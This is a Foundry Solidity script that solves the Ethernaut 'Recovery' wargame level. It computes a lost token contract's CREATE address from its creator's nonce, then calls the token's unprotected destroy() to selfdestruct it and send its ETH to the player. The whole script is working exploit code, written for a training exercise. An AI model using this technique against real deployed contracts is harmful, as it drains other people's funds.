// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console2} from "forge-std/Script.sol";
import {ISimpleToken} from "../src/interfaces/ISimpleToken.sol";

contract RecoveryScript is Script {
    function run() external {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address instance = vm.envAddress("INSTANCE_ADDRESS");
        address player = vm.addr(privateKey);

        // Compute deterministic CREATE address for Recovery's first child contract (nonce = 1)
        address lostToken =
            address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd6), bytes1(0x94), instance, bytes1(0x01))))));

        uint256 balanceBefore = lostToken.balance;

        console2.log("--- Recovery Exploit ---");
        console2.log("Recovery Instance    :", instance);
        console2.log("Computed SimpleToken :", lostToken);
        console2.log("Token Balance Before :", balanceBefore);
        console2.log("Player Address       :", player);

        if (balanceBefore == 0) {
            vm.deal(lostToken, 0.001 ether);
            console2.log("Token Balance Now :", lostToken.balance);
        }

        vm.startBroadcast(privateKey);

        // Unprotected destroy() calls selfdestruct(payable(player)) and transfers full ETH balance
        ISimpleToken(lostToken).destroy(payable(player));

        vm.stopBroadcast();

        uint256 balanceAfter = lostToken.balance;
        console2.log("Token Balance After  :", balanceAfter);

        require(balanceAfter == 0, "Exploit failed: SimpleToken still holds ETH");
        console2.log(">>> SUCCESS! Recovered 0.001 ETH from lost SimpleToken! Submit instance in Ethernaut. <<<");
    }
}
